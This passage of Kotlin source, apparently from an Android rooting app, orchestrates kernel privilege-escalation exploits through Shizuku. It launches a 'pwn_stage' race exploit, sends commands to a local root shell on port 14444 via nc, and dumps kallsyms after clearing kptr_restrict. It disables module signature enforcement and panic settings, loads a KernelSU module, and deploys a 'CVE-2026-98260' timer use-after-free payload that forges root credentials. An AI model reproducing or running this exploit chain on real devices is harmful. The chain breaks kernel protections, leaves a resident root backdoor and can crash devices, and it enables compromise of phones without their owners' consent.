                    profile("0,5,6,4", "80", "通用 {0,5,6,4} delay=80"),
                    profile("2,3,6,4", "88", "通用 {2,3,6,4} delay=88")
                )
            }
            val fastProfiles = known.mapIndexed { i, (env, note) ->
                env to "快速模式 ${i + 1}/${known.size}：$note，轮转 8 组时序…"
            }
            for ((env, label) in fastProfiles) {
                if (runStage(env, label, 75_000L, 45_000L, fatalOnMiss = false)) return@runCatching
            }
            onProgress("快速模式未命中，切换全量扫描…")
            // 硬上限 4 分钟；停滞阈值 60s→20s（2026-12-20）：
            // 正常单次 attempt 约 0.3s，偶发卡顿时约 25s/attempt；60s 阈值会让
            // 单个 attempt 卡 25s 反复刷 8 次也不触发，白耗到 4 分钟硬超时。
            // 20s 仍有 60 倍冗余，能及时止损并提示重启，避免拖到看门狗整机重启。
            runStage(
                "env REBIRTH_SCAN=1 REBIRTH_TIMING=1 ",
                "全量扫描：自动适配 CPU 组合…", 4 * 60 * 1000L, 20_000L, fatalOnMiss = true
            )
        } else {
            runStage(
                "env REBIRTH_SCAN=1 REBIRTH_TIMING=1 ",
                "启动 pwn_stage（自动适配 CPU 组合，可能需更久）…",
                4 * 60 * 1000L, 20_000L, fatalOnMiss = true
            )
        }
    }

    /** root 下 dump 本次 kallsyms，并回传内容给 App（用于 host 侧或打包的 ko_patch） */
    fun dumpKallsyms(): Result<String> = runCatching {
        val rc = rootExec("echo 0 > /proc/sys/kernel/kptr_restrict; cat /proc/kallsyms > $KS; chmod 666 $KS")
        if (rc.exitCode != 0) throw IllegalStateException("dump kallsyms failed")
        execSafe("wc -l $KS")
    }

    /** 调用 ko_patch（在 root shell 里执行，需要读写 ko 文件） */
    fun patchKo(): Result<String> = runCatching {
        val vermagic = deviceInfo().koVermagic
        val cmd = "$KO_PATCH $KSU_KO $KSU_FINAL $KS '$vermagic'"
        val r = rootExec(cmd)
        if (r.exitCode != 0) throw IllegalStateException("ko_patch failed: ${r.stderr}")
        r.stdout
    }

    /** 加载 ko：关 panic、后台 insmod */
    fun loadKo(): Result<String> = runCatching {
        val cmd = """
            echo 0 > /proc/sys/kernel/panic_on_oops 2>/dev/null
            echo 0 > /proc/sys/kernel/hung_task_panic 2>/dev/null
            echo 0 > /sys/module/module/parameters/sig_enforce 2>/dev/null
            dmesg -c >/dev/null 2>&1
            (setsid insmod $KSU_FINAL > $DEV/insmod.out 2>&1 &)
        """.trimIndent()
        val r = rootExec(cmd)
        Thread.sleep(4000)
        val mod = rootExec("grep -i kernelsu /proc/modules").stdout.trim()
        if (!mod.contains("kernelsu")) throw IllegalStateException("insmod 失败: ${r.stderr}")
        mod
    }

    /** 通过 14444 root shell 执行（提权成功后监听） */
    private fun rootExec(cmd: String, timeoutMs: Int = 60_000): ExecResult {
        val script = "printf '%s\\n' '${cmd.replace("'", "'\\''")}' | nc 127.0.0.1 14444"
        return exec(script, timeoutMs)
    }

    /**
     * Shizuku 13.x 把 newProcess 改为 private（16KB 页面安全加固），用反射调用。
     * 该方法在 Shizuku 进程内 fork shell（uid 2000），正是本提权链需要的上下文。
     */
    private fun shizukuNewProcess(cmd: Array<String>): Process {
        val m = Shizuku::class.java.getDeclaredMethod(
            "newProcess",
            Array<String>::class.java, Array<String>::class.java, String::class.java
        )
        m.isAccessible = true
        return m.invoke(null, cmd, null, null) as Process
    }

    /** 通过 Shizuku 执行命令（uid 2000），带超时 */
    private fun exec(cmd: String, timeoutMs: Int = 30_000, log: Boolean = true): ExecResult {
        val p: Process = shizukuNewProcess(arrayOf("sh", "-c", cmd))
        val stdout = StringBuilder(); val stderr = StringBuilder()
        val t1 = Thread { BufferedReader(InputStreamReader(p.inputStream)).forEachLine { stdout.appendLine(it) } }
        val t2 = Thread { BufferedReader(InputStreamReader(p.errorStream)).forEachLine { stderr.appendLine(it) } }
        t1.start(); t2.start()
        // Shizuku 的远程 Process 不支持 waitFor(timeout, unit)，会抛 "process hasn't exited"。
        // 用标准 waitFor() + 守护线程做超时兜底。
        val killer = Thread {
            try {
                Thread.sleep(timeoutMs.toLong())
                try { p.destroy() } catch (_: Throwable) {}
            } catch (_: InterruptedException) {
            }
        }
        killer.isDaemon = true
        killer.start()
        val code = try {
            p.waitFor()
            p.exitValue()
        } finally {
            killer.interrupt()
        }
        t1.join(2000); t2.join(2000)
        val result = ExecResult(code, stdout.toString(), stderr.toString())
        if (log) logExec(cmd, result, "shizuku")
        return result
    }

    /** 高频轮询专用：不写命令日志，避免 waitForIdle/runExploit 刷屏 */
    private fun execSafe(cmd: String): String = try { exec(cmd, log = false).stdout } catch (e: Throwable) { "" }

    /**
     * 启动自检 + 详细设备信息采集。走 shell（Shizuku）只读命令，不依赖 root，
     * 便于在竞态失败后从日志直接判断卡在门1（socket/网络栈）还是门2（CPU/时序）。
     * 返回多行文本，每行以 "DIAG " 开头，方便 grep。
     */
    fun dumpBootDiagnostics(): String {
        val lines = ArrayList<String>()
        fun add(tag: String, cmd: String) {
            val v = execSafe(cmd).trim().replace('\n', ' ')
            lines.add("DIAG $tag=${v.ifEmpty { "<empty>" }}")
        }
        // ---- 身份 / 芯片 ----
        add("model", "getprop ro.product.model; getprop ro.product.board")
        add("brand", "getprop ro.product.brand; getprop ro.product.manufacturer")
        add("soc_platform", "getprop ro.board.platform")
        add("soc_chipset", "getprop ro.hardware.chipset; getprop ro.chipname")
        add("android", "getprop ro.build.version.release; getprop ro.build.version.sdk")
        add("display_id", "getprop ro.build.display.id")
        add("boot_id", "cat /proc/sys/kernel/random/boot_id")
        add("kernel", "cat /proc/version")
        // ---- CPU 拓扑（关键：CPU 编号到物理核映射）----
        add("cpu_present", "cat /sys/devices/system/cpu/present 2>/dev/null")
        add("cpu_possible", "cat /sys/devices/system/cpu/possible 2>/dev/null")
        add("cpu_online", "cat /sys/devices/system/cpu/online 2>/dev/null")
        add("cpu_freqs", "for c in /sys/devices/system/cpu/cpu[0-9]*; do f=\$c/cpufreq/cpuinfo_max_freq; [ -r \$f ] && echo \"\$(basename \$c):\$(cat \$f)\"; done")
        add("cpu_clusters", "for c in /sys/devices/system/cpu/cpu[0-9]*; do p=\$c/topology/physical_package_id; [ -r \$p ] && echo \"\$(basename \$c):pkg\$(cat \$p)\"; done")
        add("cpu_capacity", "for c in /sys/devices/system/cpu/cpu[0-9]*; do p=\$c/cpu_capacity; [ -r \$p ] && echo \"\$(basename \$c):\$(cat \$p)\"; done")
        // ---- 内存 / 负载 ----
        add("meminfo", "grep -E 'MemTotal|MemAvailable|SwapTotal' /proc/meminfo")
        add("loadavg", "cat /proc/loadavg")
        add("uptime", "cat /proc/uptime")
        // ---- 门1：网络栈 / loopback / 端口（ve=99 诊断核心）----
        add("lo_addr", "ip -6 addr show lo 2>/dev/null | head -3")
        add("lo_route", "ip -6 route show table local 2>/dev/null | grep -E '::1|lo' | head -3")
        add("ipv6_enabled", "cat /proc/sys/net/ipv6/conf/all/disable_ipv6 2>/dev/null; cat /proc/sys/net/ipv6/conf/lo/disable_ipv6 2>/dev/null")
        add("port_range", "cat /proc/sys/net/ipv4/ip_local_port_range 2>/dev/null")
        add("tcp_mem", "cat /proc/sys/net/ipv4/tcp_mem 2>/dev/null")
        add("tcp_tw_reuse", "cat /proc/sys/net/ipv4/tcp_tw_reuse 2>/dev/null")
        // 直接测 ::1 回环 TCP 连接：toybox nc 支持 -6；连本机任意未监听端口会立即 refused，
        // 只要不是 EADDRNOTAVAIL 类错误就说明回环栈正常。nc 探测 1 端口看返回码区分。
        add("loopback_connect", "nc -6 -z -w 2 ::1 1 >/dev/null 2>&1; rc=\$?; if [ \$rc -eq 1 ]; then echo LOOPBACK_STACK_OK_REFUSED; elif [ \$rc -eq 0 ]; then echo LOOPBACK_PORT_OPEN; else echo \"LOOPBACK_FAIL_rc=\$rc\"; fi")
        add("race_port_probe", "for p in 20000 20001 24096; do nc -6 -z -w 1 ::1 \$p >/dev/null 2>&1; echo \"\$p:rc\$?\"; done")
        add("fd_limit", "ulimit -n")
        add("wifi_state", "settings get global wifi_on 2>/dev/null; settings get global airplane_mode_on 2>/dev/null")
        // ---- Root 通道 / 竞态残留 ----
        add("su_check", "command -v su 2>/dev/null || echo NO_SU")
        add("ksu_module", "grep -i kernelsu /proc/modules 2>/dev/null | head -2")
        add("pwn_residue", "pgrep -a pwn_stage 2>/dev/null | head -3 || echo NO_PWN")
        add("flags", "ls -l /data/local/tmp/SLIDE_FLAG /data/local/tmp/ROOTED_FLAG /data/local/tmp/pwn_auto.log 2>/dev/null")
        return lines.joinToString("\n")
    }

    // ====================================================================
    // 98260 测试链（荣耀 200 Pro / 6.1.157 适配实验）
    //
    // 背景：6.1 内核开了 CONFIG_HIDESYMS_CFI_JT，143204 链依赖的 5 个 .cfi_jt
    // 跳板被隐藏，无法复用。ExtractKit 的 CVE-2026-98260（POSIX timer UAF →
    // fake cred → ksud late-load）不依赖 CFI 跳板，作为独立测试链集成进来。
    // 这里只做「执行 + 抓日志」，不改动主提权流程。
    // ====================================================================

    /** 98260 测试链工作目录（与 ExtractKit 保持一致，payload 内嵌路径写死） */
    private const val EK_DIR = "/data/local/tmp/extract-kit"
    private const val EK_LOG = "/data/local/tmp/extract-kit/extract98260.log"

    enum class Test98260Mode(val arg: String, val label: String, val successMarkers: List<String>, val timeoutMs: Long) {
        CHECK("check", "只读自检", listOf("[check] READY"), 90_000),
        LEAK("leak", "信息泄漏", listOf("leak-only run complete"), 180_000),
        SELFTEST("selftest", "写原语自测", listOf("SELFTEST"), 240_000),
        FAKE("fake", "提取 root（会驻留）", listOf("child report uid=0", "KSU_LOADED"), 420_000),
    }

    /**
     * 运行 98260 测试链。释放 payload + device.cfg 到 extract-kit 目录，
     * 后台 setsid 启动，轮询日志回报进度，最后返回完整日志（供导出）。
     *
     * 只认定 su -c id 返回 uid=0 为真成功；payload 自报成功标记仅作参考。
     */
    fun runTest98260(
        mode: Test98260Mode,
        onProgress: (String) -> Unit,
    ): Result<String> = runCatching {
        if (!shizukuAvailable()) {
            throw IllegalStateException("Shizuku 未授权，无法执行 shell 通道")
        }
        onProgress("准备 98260 测试环境（${mode.label}）…")

        // 1) 建目录 + 按内核分支释放 payload 与 device.cfg。
        //    releaseAssets() 已把 assets/bin 下所有文件放到 /data/local/tmp，
        //    这里只需从那里复制到 extract-kit 目录并 chmod。
        //    - 5.10 / 6.1：用 fam payload（含 5.10/6.1 KMI 分支；两文件字节相同）
        //      + 对应 device.cfg（5.10 → device-5.10.cfg，6.1 → device.cfg 200 Pro）
        //    - 其他：通用 payload + device.cfg
        val kernel = deviceInfo().kernel
        val fam = kernel.startsWith("5.10.") || kernel.startsWith("6.1.")
        val payloadName = if (fam) "cve-2026-98260-uid0-6.1" else "cve-2026-98260-uid0"
        val cfgName = if (kernel.startsWith("5.10.")) "device-5.10.cfg" else "device.cfg"
        val res = exec(
            "mkdir -p $EK_DIR && " +
            "cp -f $DEV/$payloadName $EK_DIR/$payloadName 2>/dev/null && " +
            "chmod 755 $EK_DIR/$payloadName && " +
            "cp -f $DEV/$cfgName $EK_DIR/device.cfg 2>/dev/null; " +
            "ls -l $EK_DIR/$payloadName $EK_DIR/device.cfg 2>&1",
            timeoutMs = 20_000,
        )
        onProgress("deploy: exit=${res.exitCode} ${res.stdout.trim().take(200)}")
        if (!res.stdout.contains(payloadName)) {
            throw IllegalStateException("payload 释放失败：${res.stdout.trim()}")
        }

        // 2) 确认 device.cfg 就位（336B / EXKCFG01）。缺失会让 payload 回落到 6.6 编译期常量，必失败。
        val cfgCheck = execSafe("stat -c %s $EK_DIR/device.cfg 2>/dev/null; head -c 8 $EK_DIR/device.cfg 2>/dev/null")
        onProgress("device.cfg: $cfgCheck")

        // 2.5) tracefs 权限探测：98260 依赖 kmem trace 事件拿 k_itimer/cred 地址与 KASLR slide。
        //      部分机型 SELinux 会把 shell 的 tracefs 读写全挡掉（日志表现为 no_trace_records），
        //      先探测并写进日志，便于直接定位是读还是写被拒。
        val trProbe = execSafe(
            "TR=/sys/kernel/tracing; " +
            "echo \"selinux=\$(getenforce 2>/dev/null)\"; " +
            "for f in trace tracing_on per_cpu/cpu0/trace_pipe_raw " +
            "events/kmem/mm_page_alloc/format events/kmem/rss_stat/trigger " +
            "events/kmem/mm_page_alloc/enable; do " +
            "echo \"\$f r=\$([ -r \$TR/\$f ] && echo 1 || echo 0) w=\$([ -w \$TR/\$f ] && echo 1 || echo 0)\"; done"
        ).trim()
        onProgress("tracefs 探测:\n$trProbe")

        // 3) 后台 setsid 启动。FAKE 模式会驻留，绝不能在前台 waitFor。
        //    EXTRACTKIT_MGR 默认 com.sukisu.ultra（payload 内默认值），与项目行为一致。
        val cmd = "cd $EK_DIR && rm -f $EK_LOG && " +
            "(setsid ./$payloadName ${mode.arg} > $EK_LOG 2>&1 < /dev/null &)"
        exec(cmd, timeoutMs = 15_000)
        onProgress("已启动：$payloadName ${mode.arg}")

        // 4) 轮询日志：回报新行、检测成功标记 / 内核异常 / 进程驻留。
        val deadline = System.currentTimeMillis() + mode.timeoutMs
        var printed = 0
        var lastSize = -1L
        var lastChange = System.currentTimeMillis()
        var hitMarker: String? = null
        var kernelFault = false
        while (System.currentTimeMillis() < deadline) {
            val full = execSafe("cat $EK_LOG 2>/dev/null")
            val lines = full.lineSequence().toList()
            if (lines.size > printed) {
                for (i in printed until lines.size) onProgress(lines[i])
                printed = lines.size
            }
            for (m in mode.successMarkers) {
                if (full.contains(m)) { hitMarker = m; break }
            }
            // 只认真正的内核异常行，不能泛化匹配 "panic"/"oops"：
            // payload 自己会打印 "[ksu] panic_on_warn=-1"、"stage panic_on_warn ..."，
            // 泛化匹配会把这些正常日志误判成内核崩溃并提前停止轮询（200pro/6.1 实测踩过）。
            // 真正的崩溃特征：Kernel panic / Oops: / Fatal exception / 高通 AP_S_PANIC。
            if (regexKernelFault.containsMatchIn(full)) {
                kernelFault = true
            }
            val size = execSafe("stat -c %s $EK_LOG 2>/dev/null").trim().toLongOrNull() ?: 0L
            if (size != lastSize) { lastSize = size; lastChange = System.currentTimeMillis() }

            if (hitMarker != null) {
                onProgress("命中成功标记：$hitMarker（是否 root 需下面 su -c id 确认）")
                break
            }
            if (kernelFault) {
                onProgress("!! 日志出现内核异常特征，设备可能重启")
                break
            }
            // 非 FAKE 模式：进程正常退出且日志不再增长即结束
            val alive = execSafe("pgrep -x $payloadName | head -1").trim().isNotEmpty()
            if (!alive && size > 0 && System.currentTimeMillis() - lastChange > 3000) {
                onProgress("payload 已退出")
                break
            }
            // FAKE 驻留后日志停更：让轮询再宽限 8 秒收集 late-load 结果
            if (mode == Test98260Mode.FAKE && alive && System.currentTimeMillis() - lastChange > 8_000) {
                onProgress("payload 已驻留（进程按住），停止轮询；清理只能重启设备")
                break
            }
            Thread.sleep(1500)
        }

        // 5) 最终判定：只认 su -c id。
        val su = execSafe("su -c id 2>&1").trim()
        val rooted = su.contains("uid=0")
        onProgress("校验 su -c id → ${su.ifEmpty { "(无输出)" }}")
        onProgress(
            if (rooted) "98260 测试：已确认 uid=0"
            else "98260 测试：未取得 root（标记${if (hitMarker != null) "命中 $hitMarker 但" else "未命中"}）"
        )

        // 6) 返回完整日志（含一行总结）供导出
        val finalLog = execSafe("cat $EK_LOG 2>/dev/null")
        buildString {
            appendLine("=== 98260 测试 · ${mode.label} ===")
            appendLine("kernel: ${execSafe("cat /proc/version").trim()}")
            appendLine("marker: ${hitMarker ?: "(none)"}")
            appendLine("su -c id: ${su.ifEmpty { "(无输出)" }}")
            appendLine("rooted: $rooted")
            appendLine("=== payload 日志 ===")
            append(finalLog)
        }
    }

    /** 读取 98260 最近一次完整日志（供导出按钮使用） */
    fun readTest98260Log(): String = runCatching { execSafe("cat $EK_LOG 2>/dev/null") }.getOrDefault("")

    data class ExecResult(val exitCode: Int, val stdout: String, val stderr: String)
}
